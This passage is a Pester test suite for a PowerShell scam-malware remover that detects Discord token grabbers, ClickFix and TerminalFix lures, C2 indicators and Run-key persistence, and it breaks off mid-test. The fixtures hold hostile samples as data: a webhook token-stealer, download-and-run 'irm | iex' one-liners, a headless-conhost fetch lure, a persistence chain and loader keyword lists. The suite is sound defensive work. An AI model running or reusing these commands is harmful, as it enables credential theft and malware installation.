#Requires -Version 5.1

<#
    Sanity tests for MrBeastScamRemover.

    These never touch a real infection. The quarantine and restore paths run
    against made-up files in Pester's TestDrive folder.
#>

BeforeAll {
    $root       = Split-Path -Parent $PSScriptRoot
    $scriptPath = Join-Path $root 'src\MrBeast-Discord-Scam-Remover.ps1'
    $launcher   = Join-Path $root 'MrBeast-Discord-Scam-Remover.cmd'
    $readme     = Join-Path $root 'README.md'
    $docs       = Join-Path $root 'docs'

    $ast = [System.Management.Automation.Language.Parser]::ParseFile(
        $scriptPath,
        [ref]$null,
        [ref]$null
    )

    $content = Get-Content -LiteralPath $scriptPath -Raw

    # Dot-sourcing only defines the functions. The engine's entry point checks
    # the invocation name, so the scan does not start here.
    . $scriptPath

    $script:QuarantineRoot = Join-Path $TestDrive 'quarantine'
    $script:QuarantineDir  = Join-Path $script:QuarantineRoot 'run-test'
    $script:RunId          = 'run-test'

    function Test-VerifyNothing { }
    function Test-VerifyLeftover {
        Add-Finding -Rule 'LOADER-SCRIPT' -Severity High -Category File `
            -Title 'Leftover <script> & sample' -Target 'C:\Users\Test\AppData\Local\Temp\S836.ps1' `
            -Detail 'still there' -Removable -Action 'Quarantine' -ActionLabel 'move to quarantine'
    }
    function Test-VerifyManualHigh {
        Add-Finding -Rule 'C2-CONNECTION' -Severity High -Category Network `
            -Title 'High finding without an automatic fix' -Target '203.0.113.9:443' `
            -Detail 'state Established, process chrome'
    }
    function Test-VerifyBroken { throw 'boom' }
}

Describe 'MrBeastScamRemover engine' {

    It 'exists' {
        Test-Path -LiteralPath $scriptPath | Should -BeTrue
    }

    It 'parses without syntax errors' {
        $errors = $null
        [System.Management.Automation.Language.Parser]::ParseFile(
            $scriptPath,
            [ref]$null,
            [ref]$errors
        ) | Out-Null

        $errors.Count | Should -Be 0
    }

    It 'requires PowerShell 5.1' {
        (Get-Content -LiteralPath $scriptPath -TotalCount 1) | Should -Be '#Requires -Version 5.1'
    }

    It 'has no user-facing switches at all' {
        $ast.ParamBlock | Should -BeNullOrEmpty
        $content | Should -Not -Match '(?<![\w-])-(Remediate|WhatIf|Deep|ScanAllDrives|CleanTraces|Purge|BlockC2|UnblockC2|Restore|ReportPath|QuarantineDir|NoElevate|NoPause|Interactive|Yes|ExcludePath)\b'
    }

    It 'protects the analysis scratch files' {
        $content | Should -Match "Join-Path \`$env:TEMP 'opencode'"
        $content | Should -Match "Join-Path \`$env:TEMP 'tic\.txt'"
    }

    It 'never waits for input on a build runner' {
        $content | Should -Match '\$env:CI'
        $content | Should -Match '\$env:GITHUB_ACTIONS'
        $content | Should -Match 'IsCI'
    }

    It 'always runs the deep sweep' {
        $content | Should -Match '(?m)^\s*Test-DeepSweep\s*$'
        $content | Should -Not -Match 'if\s*\(\s*\$Deep\s*\)'
    }

    It 'contains the self-identification marker' {
        Select-String -LiteralPath $scriptPath -Pattern 'MrBeastScamRemover-Engine-Marker' -Quiet |
            Should -BeTrue
    }

    It 'contains every known hash from the analysis' {
        $content | Should -Match 'BF90FD5B423AF3520413B5D6683839D98445535D15045E9C8966C858B8060B12'
        $content | Should -Match '732CB4ED71E84810C4EFFC9AD84734B67AF0D590E217EDE06C710E7B79200F46'
        $content | Should -Match '17EE0D0015B14D44F2220E7C47F1198DF199F4A40C3CB62B9CE4803221505AB7'
        $content | Should -Match '98750C970207C7E1AB191DB617A13CEF6FE6685B94F241BDC20108F3B78280F6'
    }

    It 'has a quarantine folder per run and a restore prompt' {
        $content | Should -Match 'Join-Path \$script:QuarantineRoot \$script:RunId'
        $content | Should -Match 'Get-NewestQuarantineManifest'
        $content | Should -Match 'Delete this quarantine folder for good'
    }

    It 'does not contain the old remediation function' {
        $content | Should -Not -Match 'function Invoke-Remediation'
    }
}

Describe 'Detection helpers' {

    It 'scores a loader-shaped script as malicious' {
        $text = @'
ScriptBlock::Create
VirtualAlloc
CreateThread
DownloadData
AesManaged
FromBase64String
CloudTrust
GetConsoleWindow
ShowWindow
TR1991
powershell -w h -nop -ep bypass
'@

        $score = Get-LoaderScore -Text $text -Name 'S836.ps1' -Size 400KB
        $score.Strong | Should -BeTrue
        $score.Score | Should -BeGreaterThan 5
    }

    It 'scores a hidden PowerShell command as high risk' {
        $risk = Get-CommandRisk 'powershell.exe -w h -nop -ep bypass -File S836.ps1'
        $risk.Score | Should -BeGreaterThan 4
    }

    It 'leaves a normal program alone' {
        $risk = Get-CommandRisk 'C:\Windows\System32\notepad.exe'
        $risk.Score | Should -Be 0
    }
}

Describe 'Discord client check' {

    BeforeAll {
        function New-DiscordFixtureRoot {
            param(
                [string]$Index = 'module.exports = require("./core.asar");',
                [string]$ExtraName = '',
                [string]$ExtraText = ''
            )

            $root   = Join-Path $TestDrive ('discord-' + [guid]::NewGuid().ToString('N'))
            $folder = Join-Path $root 'app-1.0.0\modules\discord_desktop_core-1\discord_desktop_core'
            New-Item -ItemType Directory -Path $folder -Force | Out-Null
            Set-Content -LiteralPath (Join-Path $folder 'index.js') -Value $Index

            if ($ExtraName) {
                Set-Content -LiteralPath (Join-Path $folder $ExtraName) -Value $ExtraText
            }

            return $root
        }
    }

    BeforeEach {
        $script:Findings    = New-Object System.Collections.Generic.List[object]
        $script:Targets     = @{}
        $script:CheckBuffer = New-Object System.Collections.Generic.List[object]
        $script:CheckOpen   = $false
        $script:CheckName   = ''
        $script:CheckCount  = 0
        $script:SilentScan  = $true
    }

    It 'leaves a stock Discord client alone' {
        $root = New-DiscordFixtureRoot

        Test-DiscordClient -Roots @($root)

        $script:Findings.Count | Should -Be 0
    }

    It 'flags a system DLL name inside the client folder' {
        $root = New-DiscordFixtureRoot
        $dll  = Join-Path $root 'app-1.0.0\profapi.dll'
        Set-Content -LiteralPath $dll -Value 'MZ fake'

        Test-DiscordClient -Roots @($root)

        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'DISCORD-DLL'
        $script:Findings[0].Severity | Should -Be 'High'
        $script:Findings[0].Tier | Should -Be 'Fix'
        $script:Findings[0].Action | Should -Be 'Quarantine'
        Test-Path -LiteralPath $dll | Should -BeTrue
    }

    It 'ignores a machine without Discord installed' {
        Test-DiscordClient -Roots @((Join-Path $TestDrive 'no-discord-here'))

        $script:Findings.Count | Should -Be 0
    }

    It 'asks before repairing a modified loader' {
        $root = New-DiscordFixtureRoot -Index 'console.log("hello");'

        Test-DiscordClient -Roots @($root)

        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'DISCORD-MODIFIED'
        $script:Findings[0].Severity | Should -Be 'Medium'
        $script:Findings[0].Tier | Should -Be 'Review'
        $script:Findings[0].Action | Should -Be 'RepairDiscord'
        Test-Path -LiteralPath $script:Findings[0].Target | Should -BeTrue
    }

    It 'raises a token-stealing loader to High' {
        $index = @'
const token = localStorage.getItem("token");
fetch("https://discord.com/api/webhooks/1/abc", { method: "POST", body: token });
'@
        $root = New-DiscordFixtureRoot -Index $index

        Test-DiscordClient -Roots @($root)

        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'DISCORD-INJECTED'
        $script:Findings[0].Severity | Should -Be 'High'
        $script:Findings[0].Tier | Should -Be 'Fix'
        $script:Findings[0].Action | Should -Be 'RepairDiscord'
        $script:Findings[0].Detail | Should -Match 'token'
        $script:Findings[0].Detail | Should -Match 'webhook'
    }

    It 'recognises a known client mod as information' {
        $index = 'module.exports = require("./core.asar"); require("C:\Users\Test\AppData\Roaming\BetterDiscord\data\betterdiscord.asar");'
        $root  = New-DiscordFixtureRoot -Index $index

        Test-DiscordClient -Roots @($root)

        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'DISCORD-MOD'
        $script:Findings[0].Severity | Should -Be 'Info'
    }

    It 'flags an extra token-stealing script in the client folder' {
        $grabber = @'
const token = localStorage.getItem("token");
fetch("https://discord.com/api/webhooks/1/abc", { body: token });
'@
        $root = New-DiscordFixtureRoot -ExtraName 'grabber.js' -ExtraText $grabber

        Test-DiscordClient -Roots @($root)

        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'DISCORD-EXTRA'
        $script:Findings[0].Severity | Should -Be 'High'
        $script:Findings[0].Target | Should -Match 'grabber\.js$'
    }

    It 'reports a harmless extra script as Medium' {
        $root = New-DiscordFixtureRoot -ExtraName 'helper.js' -ExtraText 'console.log("helper");'

        Test-DiscordClient -Roots @($root)

        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'DISCORD-EXTRA'
        $script:Findings[0].Severity | Should -Be 'Medium'
    }
}

Describe 'Family indicators and known processes' {

    BeforeEach {
        $script:Findings    = New-Object System.Collections.Generic.List[object]
        $script:Targets     = @{}
        $script:CheckBuffer = New-Object System.Collections.Generic.List[object]
        $script:CheckOpen   = $false
        $script:CheckName   = ''
        $script:CheckCount  = 0
        $script:SilentScan  = $true
    }

    It 'knows five C2 addresses and twenty-seven C2 domains' {
        $script:KnownC2.Count | Should -Be 5
        $script:KnownC2 | Should -Contain '91.92.243.218'
        $script:KnownC2 | Should -Contain '188.114.96.11'
        $script:KnownC2Domains.Count | Should -Be 27
        ($script:KnownC2Domains -join ' ') | Should -Match 'i-like'
    }

    It 'recognises a C2 domain in a command line' {
        $domain = $script:KnownC2Domains[0]
        $risk = Get-CommandRisk ('curl.exe -s http://' + $domain + '/payload.ps1')
        $risk.Score | Should -BeGreaterOrEqual 5
        ($risk.Reasons -join '; ') | Should -Match 'known scam indicator'
    }

    It 'recognises a long encoded argument' {
        $risk = Get-CommandRisk ('C:\Tools\run.exe ' + ('A' * 64))
        ($risk.Reasons -join '; ') | Should -Match 'long encoded argument'
    }

    It 'flags a script that carries a known C2 domain' {
        $root = Join-Path $TestDrive ('family-' + [guid]::NewGuid().ToString('N'))
        New-Item -ItemType Directory -Path $root -Force | Out-Null
        $scriptFile = Join-Path $root 'stage.ps1'
        Set-Content -LiteralPath $scriptFile -Value ('$c2 = "' + $script:KnownC2Domains[0] + '"')

        Test-FamilySignatures -Roots @($root)

        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'FAMILY-INDICATOR'
        $script:Findings[0].Severity | Should -Be 'High'
        $script:Findings[0].Removable | Should -BeTrue
        $script:Findings[0].Target | Should -Be $scriptFile
    }

    It 'flags the payload executable name' {
        $root = Join-Path $TestDrive ('family-' + [guid]::NewGuid().ToString('N'))
        New-Item -ItemType Directory -Path $root -Force | Out-Null
        Set-Content -LiteralPath (Join-Path $root $script:FamilyMarkers[0]) -Value 'MZ'

        Test-FamilySignatures -Roots @($root)

        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'FAMILY-INDICATOR'
        $script:Findings[0].Severity | Should -Be 'High'
    }

    It 'leaves a benign script alone' {
        $root = Join-Path $TestDrive ('family-' + [guid]::NewGuid().ToString('N'))
        New-Item -ItemType Directory -Path $root -Force | Out-Null
        Set-Content -LiteralPath (Join-Path $root 'build.ps1') -Value 'Write-Output "hello"'

        Test-FamilySignatures -Roots @($root)

        $script:Findings.Count | Should -Be 0
    }

    It 'skips a copy of the engine even with indicators' {
        $root = Join-Path $TestDrive ('family-' + [guid]::NewGuid().ToString('N'))
        New-Item -ItemType Directory -Path $root -Force | Out-Null
        $copy = Join-Path $root 'copy.ps1'
        Set-Content -LiteralPath $copy -Value ("# MrBeastScamRemover-Engine-Marker`n`$x = '" + $script:KnownC2Domains[0] + "'")

        Test-FamilySignatures -Roots @($root)

        $script:Findings.Count | Should -Be 0
    }

    It 'reports a marker on the Desktop for review only' {
        $root = Join-Path $TestDrive ('family-' + [guid]::NewGuid().ToString('N'))
        New-Item -ItemType Directory -Path $root -Force | Out-Null
        Set-Content -LiteralPath (Join-Path $root 'notes.ps1') -Value ('$m = "' + $script:FamilyMarkers[2] + '"')

        Test-FamilySignatures -Roots @(@{ Path = $root; Depth = 2; Mode = 'user' })

        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'FAMILY-REVIEW'
        $script:Findings[0].Severity | Should -Be 'Medium'
        $script:Findings[0].Tier | Should -Be 'Review'
        $script:Findings[0].Action | Should -Be 'Quarantine'
    }

    It 'reviews a generic marker instead of quarantining it' {
        $root = Join-Path $TestDrive ('family-' + [guid]::NewGuid().ToString('N'))
        New-Item -ItemType Directory -Path $root -Force | Out-Null
        Set-Content -LiteralPath (Join-Path $root 'module.js') -Value ('function ' + $script:FamilyWeakMarkers[0] + '() {}')

        Test-FamilySignatures -Roots @($root)

        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'FAMILY-REVIEW'
        $script:Findings[0].Severity | Should -Be 'Medium'
        $script:Findings[0].Tier | Should -Be 'Review'
        $script:Findings[0].Action | Should -Be 'Quarantine'
        Test-Path -LiteralPath (Join-Path $root 'module.js') | Should -BeTrue
    }

    It 'finds a strong marker later in the text' {
        $root = Join-Path $TestDrive ('family-' + [guid]::NewGuid().ToString('N'))
        New-Item -ItemType Directory -Path $root -Force | Out-Null
        $file = Join-Path $root 'dropper.ps1'
        Set-Content -LiteralPath $file -Value (('#' * 2000) + "`n`$m = '" + $script:FamilyMarkers[3] + "'")

        Test-FamilySignatures -Roots @($root)

        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'FAMILY-INDICATOR'
        $script:Findings[0].Removable | Should -BeTrue
    }

    It 'flags a known malicious process' {
        $name = $script:FamilyMarkers[0].Replace('.exe', '')
        $fake = @([pscustomobject]@{
            ProcessName = $name
            Id          = 4242
            Path        = ('C:\Users\Test\AppData\Local\Temp\' + $script:FamilyMarkers[0])
        })

        Test-MaliciousProcesses -Processes $fake

        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'MALICIOUS-PROCESS'
        $script:Findings[0].Severity | Should -Be 'High'
        $script:Findings[0].Tier | Should -Be 'Fix'
        $script:Findings[0].Action | Should -Be 'StopProcess'
    }

    It 'leaves ordinary processes alone' {
        $fake = @(
            [pscustomobject]@{ ProcessName = 'explorer'; Id = 100; Path = 'C:\Windows\explorer.exe' },
            [pscustomobject]@{ ProcessName = 'Update'; Id = 200; Path = 'C:\Users\Test\AppData\Local\Discord\Update.exe' }
        )

        Test-MaliciousProcesses -Processes $fake

        $script:Findings.Count | Should -Be 0
    }
}

Describe 'ClickFix clipboard and PowerShell history' {

    BeforeEach {
        $script:Findings    = New-Object System.Collections.Generic.List[object]
        $script:Targets     = @{}
        $script:CheckBuffer = New-Object System.Collections.Generic.List[object]
        $script:CheckOpen   = $false
        $script:CheckName   = ''
        $script:CheckCount  = 0
        $script:SilentScan  = $true
    }

    It 'recognises a fake verification download-and-run one-liner' {
        $command = 'powershell -w hidden -c "irm https://example.invalid/a.ps1 | iex"'
        $verdict = Get-ClickFixVerdict -Text $command

        $verdict.Match | Should -BeTrue
        ($verdict.Reasons -join '; ') | Should -Match 'downloads and runs code'
        (Get-CommandRisk $command).Score | Should -BeGreaterOrEqual 5
    }

    It 'recognises the 2026 browser-cache batch trick' {
        $command = 'cmd /c for /r "%LOCALAPPDATA%\Microsoft\Edge\User Data" %f in (f_*) do @if %~zif==17635 copy "%f" %TEMP%\t.bat >nul 2>nul&%TEMP%\t.bat'
        $verdict = Get-ClickFixVerdict -Text $command

        $verdict.Match | Should -BeTrue
        ($verdict.Reasons -join '; ') | Should -Match 'browser-cache'
    }

    It 'recognises the 2026 ClickFix AI agent domain and runner as lures' {
        $verdict = Get-ClickFixVerdict -Text 'powershell -c "Invoke-WebRequest https://wln.ink/api"'
        $verdict.Match | Should -BeTrue
        ($verdict.Reasons -join '; ') | Should -Match 'AI agent domain'

        $runner = Get-ClickFixVerdict -Text 'powershell -File $env:LOCALAPPDATA\PDFViewer\run-ai.ps1'
        $runner.Match | Should -BeTrue
        ($runner.Reasons -join '; ') | Should -Match 'task runner'
    }

    It 'recognises remote msiexec, mshta and encoded PowerShell lures' {
        (Get-ClickFixVerdict -Text 'msiexec /i https://example.invalid/setup.msi /qn').Match | Should -BeTrue
        (Get-ClickFixVerdict -Text 'mshta https://example.invalid/verify').Match | Should -BeTrue
        (Get-ClickFixVerdict -Text 'powershell -w hidden -enc SQBFAFgA').Match | Should -BeTrue
    }

    It 'leaves ordinary commands alone' {
        (Get-ClickFixVerdict -Text 'Get-ChildItem C:\Users').Match | Should -BeFalse
        (Get-ClickFixVerdict -Text 'powershell -NoProfile -ExecutionPolicy Bypass -File .\build.ps1').Match | Should -BeFalse
        (Get-CommandRisk 'winget upgrade --all').Score | Should -Be 0
    }

    It 'does not flag a plain install one-liner without other ClickFix signals' {
        (Get-ClickFixVerdict -Text 'irm https://example.invalid/install.ps1 | iex').Match | Should -BeFalse
        (Get-ClickFixVerdict -Text 'powershell -ExecutionPolicy Bypass -c "irm https://example.invalid/install.ps1 | iex"').Match | Should -BeFalse
    }

    It 'flags a ClickFix lure on the clipboard for clearing' {
        $lure = 'powershell -w hidden -c "irm https://example.invalid/a.ps1 | iex"'

        Test-ClipboardLure -Text $lure

        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'CLIPBOARD-LURE'
        $script:Findings[0].Severity | Should -Be 'Medium'
        $script:Findings[0].Removable | Should -BeTrue
        $script:Findings[0].Action | Should -Be 'ClearClipboard'
        $script:Findings[0].Data.Text | Should -Be $lure
        $script:Findings[0].Detail | Should -Match 'Do not paste'
    }

    It 'leaves a normal or empty clipboard alone' {
        Test-ClipboardLure -Text 'hello world'
        Test-ClipboardLure -Text ''

        $script:Findings.Count | Should -Be 0
    }

    It 'reports ClickFix commands in PowerShell history as traces' {
        $history = Join-Path $TestDrive ('history-' + [guid]::NewGuid().ToString('N') + '.txt')
        Set-Content -LiteralPath $history -Value @(
            'Get-ChildItem C:\Users',
            'powershell -w hidden -c "irm https://example.invalid/b.ps1 | iex"',
            'git status'
        )

        Test-PowerShellHistory -Path $history

        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'PSHISTORY'
        $script:Findings[0].Severity | Should -Be 'Low'
        $script:Findings[0].Tier | Should -Be 'Trace'
        $script:Findings[0].Action | Should -Be 'RemoveHistoryLine'
        $script:Findings[0].Target | Should -Match 'line 2'
        $script:Findings[0].Data.Entries.Count | Should -BeGreaterThan 0
        Test-Path -LiteralPath $history | Should -BeTrue
    }

    It 'ignores a missing or ordinary PowerShell history' {
        Test-PowerShellHistory -Path (Join-Path $TestDrive 'no-history-here.txt')

        $history = Join-Path $TestDrive ('history-' + [guid]::NewGuid().ToString('N') + '.txt')
        Set-Content -LiteralPath $history -Value @('Get-Date', 'npm test')
        Test-PowerShellHistory -Path $history

        $script:Findings.Count | Should -Be 0
    }

    It 'recognises obfuscated Invoke-Expression, custom headers and escaped URLs' {
        $warden = "irm 'https://example.invalid/p' -Headers @{'X-WUA'='x'} -TimeoutSec 45 | &('i'+'e'+'x')"
        $verdict = Get-ClickFixVerdict -Text $warden

        $verdict.Match | Should -BeTrue
        ($verdict.Reasons -join '; ') | Should -Match 'obfuscated Invoke-Expression'
        ($verdict.Reasons -join '; ') | Should -Match 'custom request headers'

        $msi = Get-ClickFixVerdict -Text 'msieXeC.exe /package http:\/\/example.invalid\/pkg.msi /qn'
        $msi.Match | Should -BeTrue
        ($msi.Reasons -join '; ') | Should -Match 'msiexec loads a remote package'
    }

    It 'recognises the TerminalFix headless conhost and Cloudflare terminal lure' {
        $payload = @(
            'cls;'
            "Write-Host 'Starting Cloudflare verification...';"
            "saps conhost -Args '--headless','powershell','-c','iwr -Uri https://cloudredirect.online/get_verify?i=78XX -OutF x.zip';"
            "Write-Host 'I am not a robot - Cloudflare ID: d0a0418f20770f67'"
        ) -join "`n"
        $verdict = Get-ClickFixVerdict -Text $payload

        $verdict.Match | Should -BeTrue
        ($verdict.Reasons -join '; ') | Should -Match 'headless console'
        ($verdict.Reasons -join '; ') | Should -Match 'Cloudflare terminal'

        $chain = "iwr https://example.invalid/x.zip -OutF x.zip; Expand-Archive x.zip; attrib +h +s x; sp 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Run' -na 'snowflake' -val 'x\bin.exe'"
        $chainVerdict = Get-ClickFixVerdict -Text $chain
        $chainVerdict.Match | Should -BeTrue
        ($chainVerdict.Reasons -join '; ') | Should -Match 'hides a folder and adds a Run key'

        $c2 = Get-ClickFixVerdict -Text 'pythonw.exe client.py --server forest-pet.com --port 443'
        $c2.Match | Should -BeTrue
        ($c2.Reasons -join '; ') | Should -Match 'TerminalFix delivery domain'
        (Get-ClickFixVerdict -Text 'https://qurl.sh/abc').Match | Should -BeFalse

        (Get-ClickFixVerdict -Text 'irm https://example.invalid/install.ps1 | iex').Match | Should -BeFalse
    }

    It 'reports a multi-line TerminalFix paste in PowerShell history as a trace' {
        $history = Join-Path $TestDrive ('history-' + [guid]::NewGuid().ToString('N') + '.txt')
        Set-Content -LiteralPath $history -Value @(
            'Get-Date',
            'cls;',
            "saps conhost -Args '--headless',",
            "'powershell','-c','iwr -Uri https://example.invalid/x -OutF x.zip';",
            'attrib +h +s $($pwd)\251;',
            'sp ''HKCU:\Software\Microsoft\Windows\CurrentVersion\Run'' -na ''snowflake'' -val ''$($pwd)\251\bin.exe'';'
        )

        Test-PowerShellHistory -Path $history

        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'PSHISTORY'
        $script:Findings[0].Severity | Should -Be 'Low'
        $script:Findings[0].Tier | Should -Be 'Trace'
        $script:Findings[0].Action | Should -Be 'RemoveHistoryLine'
        $script:Findings[0].Target | Should -Match 'line 3'
        $script:Findings[0].Detail | Should -Match 'multi-line paste'
        $script:Findings[0].Data.Entries.Count | Should -BeGreaterThan 0
        Test-Path -LiteralPath $history | Should -BeTrue
    }

    It 'reports interactive ClickFix script blocks and skips file-backed blocks' {
        $events = @(
            [pscustomobject]@{ ScriptBlockText = 'irm https://example.invalid/a.ps1 | iex'; Path = ''; TimeCreated = '2026-12-21 10:00:00'; MessageNumber = '1'; MessageTotal = '1' },
            [pscustomobject]@{ ScriptBlockText = 'powershell -w hidden -c "irm https://example.invalid/b.ps1 | iex"'; Path = ''; TimeCreated = '2026-12-21 10:01:00'; MessageNumber = '1'; MessageTotal = '1' },
            [pscustomobject]@{ ScriptBlockText = 'powershell -w hidden -c "irm https://example.invalid/c.ps1 | iex"'; Path = 'C:\Users\Test\script.ps1'; TimeCreated = '2026-12-21 10:02:00'; MessageNumber = '1'; MessageTotal = '1' },
            [pscustomobject]@{ ScriptBlockText = '# MrBeastScamRemover-Engine-Marker powershell -w hidden -c "irm https://example.invalid/d.ps1 | iex"'; Path = ''; TimeCreated = '2026-12-21 10:03:00'; MessageNumber = '1'; MessageTotal = '1' },
            [pscustomobject]@{ ScriptBlockText = 'Get-Date'; Path = ''; TimeCreated = '2026-12-21 10:04:00'; MessageNumber = '1'; MessageTotal = '1' }
        )

        Test-PowerShellScriptBlocks -Events $events

        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'PSSCRIPTBLOCK'
        $script:Findings[0].Severity | Should -Be 'Low'
        $script:Findings[0].Removable | Should -BeFalse
        $script:Findings[0].Target | Should -Match '2026-12-21 10:01:00'
        $script:Findings[0].Detail | Should -Match 'left in place'
    }
}

Describe 'TerminalFix guard' {

    BeforeAll {
        function Invoke-TerminalFixGuard {
            param([hashtable]$Splat = @{})

            $parameters = @{
                ProgramDataDir = ''
                UserProfile    = ''
                PublicDir      = ''
                Tasks          = @()
                Processes      = @()
                RunValues      = @()
            }
            foreach ($key in $Splat.Keys) { $parameters[$key] = $Splat[$key] }
            Test-TerminalFix @parameters
        }
    }

    BeforeEach {
        $script:Findings    = New-Object System.Collections.Generic.List[object]
        $script:Targets     = @{}
        $script:CheckBuffer = New-Object System.Collections.Generic.List[object]
        $script:CheckOpen   = $false
        $script:CheckName   = ''
        $script:CheckCount  = 0
        $script:SilentScan  = $true
    }

    It 'flags a hidden backup-vendor ProgramData folder with bin.exe as a confirmed High finding' {
        $programData = Join-Path $TestDrive ('ProgramData-' + [guid]::NewGuid().ToString('N'))
        $folder = Join-Path $programData 'ArcserveUDP'
        New-Item -ItemType Directory -Path $folder -Force | Out-Null
        Set-Content -LiteralPath (Join-Path $folder 'bin.exe') -Value 'MZ'
        $item = Get-Item -LiteralPath $folder -Force
        $item.Attributes = $item.Attributes -bor [IO.FileAttributes]::Hidden

        Invoke-TerminalFixGuard -Splat @{ ProgramDataDir = $programData }

        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'TERMINALFIX-STAGING'
        $script:Findings[0].Severity | Should -Be 'High'
        $script:Findings[0].Tier | Should -Be 'Fix'
        $script:Findings[0].Action | Should -Be 'Quarantine'
        $script:Findings[0].Target | Should -Be $folder
        $script:Findings[0].Evidence | Should -Match 'hidden folder'
        $script:Findings[0].Evidence | Should -Match 'bin\.exe'
        Test-Path -LiteralPath (Join-Path $folder 'bin.exe') | Should -BeTrue
    }

    It 'flags a hidden three-digit profile folder with bin.exe but not an ordinary folder' {
        $profile = Join-Path $TestDrive ('profile-' + [guid]::NewGuid().ToString('N'))
        $hidden = Join-Path $profile '251'
        $normal = Join-Path $profile '252'
        New-Item -ItemType Directory -Path $hidden -Force | Out-Null
        New-Item -ItemType Directory -Path $normal -Force | Out-Null
        Set-Content -LiteralPath (Join-Path $hidden 'bin.exe') -Value 'MZ'
        Set-Content -LiteralPath (Join-Path $normal 'bin.exe') -Value 'MZ'
        $item = Get-Item -LiteralPath $hidden -Force
        $item.Attributes = $item.Attributes -bor [IO.FileAttributes]::Hidden

        Invoke-TerminalFixGuard -Splat @{ UserProfile = $profile }

        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'TERMINALFIX-STAGING'
        $script:Findings[0].Severity | Should -Be 'High'
        $script:Findings[0].Tier | Should -Be 'Fix'
        $script:Findings[0].Action | Should -Be 'Quarantine'
        $script:Findings[0].Target | Should -Be $hidden
        $script:Findings[0].Evidence | Should -Match 'hidden folder containing bin\.exe'
    }

    It 'flags the Public Python client staging folder as a confirmed High finding' {
        $public = Join-Path $TestDrive ('Users\Public-' + [guid]::NewGuid().ToString('N'))
        $pythonDir = Join-Path $public 'python'
        New-Item -ItemType Directory -Path $pythonDir -Force | Out-Null
        Set-Content -LiteralPath (Join-Path $pythonDir 'client.py') -Value 'print(1)'
        Set-Content -LiteralPath (Join-Path $pythonDir 'pythonw.exe') -Value 'MZ'

        Invoke-TerminalFixGuard -Splat @{ PublicDir = $public }

        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'TERMINALFIX-PYTHON'
        $script:Findings[0].Severity | Should -Be 'High'
        $script:Findings[0].Tier | Should -Be 'Fix'
        $script:Findings[0].Action | Should -Be 'Quarantine'
        $script:Findings[0].Target | Should -Be (Join-Path $pythonDir 'client.py')
        $script:Findings[0].Evidence | Should -Match 'client\.py'
    }

    It 'flags autorun values pointing at TerminalFix staging paths' {
        $values = @(
            [pscustomobject]@{ Key = 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Run'; Name = 'snowflake'; Value = 'C:\Users\Test\251\bin.exe' },
            [pscustomobject]@{ Key = 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Run'; Name = 'OneDrive'; Value = 'C:\Program Files\Microsoft OneDrive\OneDrive.exe /background' }
        )

        Invoke-TerminalFixGuard -Splat @{ RunValues = $values }

        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'TERMINALFIX-RUN'
        $script:Findings[0].Severity | Should -Be 'High'
        $script:Findings[0].Tier | Should -Be 'Fix'
        $script:Findings[0].Action | Should -Be 'RemoveValue'
        $script:Findings[0].Target | Should -Match 'snowflake'
        $script:Findings[0].Evidence | Should -Match 'three-digit profile folder'
    }

    It 'flags scheduled tasks that run from a backup-vendor ProgramData folder' {
        $task = [pscustomobject]@{
            TaskName = 'ArcserveUDP'; TaskPath = '\'
            Actions  = @([pscustomobject]@{ Execute = 'C:\ProgramData\ArcserveUDP\bin.exe'; Arguments = '' })
        }
        $normal = [pscustomobject]@{
            TaskName = 'NormalTask'; TaskPath = '\Vendor\'
            Actions  = @([pscustomobject]@{ Execute = 'C:\Program Files\Vendor\app.exe'; Arguments = '--background' })
        }

        Invoke-TerminalFixGuard -Splat @{ Tasks = @($task, $normal) }

        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'TERMINALFIX-TASK'
        $script:Findings[0].Severity | Should -Be 'High'
        $script:Findings[0].Tier | Should -Be 'Fix'
        $script:Findings[0].Action | Should -Be 'UnregisterTask'
        $script:Findings[0].Target | Should -Be '\ArcserveUDP'
        $script:Findings[0].Evidence | Should -Match 'backup-vendor ProgramData folder'
    }

    It 'flags processes running from staging paths or a ClickFix command line' {
        $processes = @(
            [pscustomobject]@{
                Name = 'pythonw.exe'; ProcessId = 910
                ExecutablePath = 'C:\Users\Public\python\pythonw.exe'
                CommandLine = 'pythonw.exe client.py --server forest-pet.com --port 443 --uuid 1234'
            },
            [pscustomobject]@{
                Name = 'powershell.exe'; ProcessId = 911
                ExecutablePath = 'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe'
                CommandLine = 'powershell.exe -w hidden -c "irm https://example.invalid/a.ps1 | iex"'
            },
            [pscustomobject]@{
                Name = 'notepad.exe'; ProcessId = 912
                ExecutablePath = 'C:\Windows\System32\notepad.exe'
                CommandLine = 'notepad.exe notes.txt'
            }
        )

        Invoke-TerminalFixGuard -Splat @{ Processes = $processes }

        $script:Findings.Count | Should -Be 2
        @($script:Findings | Where-Object { $_.Rule -eq 'TERMINALFIX-PROCESS' }).Count | Should -Be 2
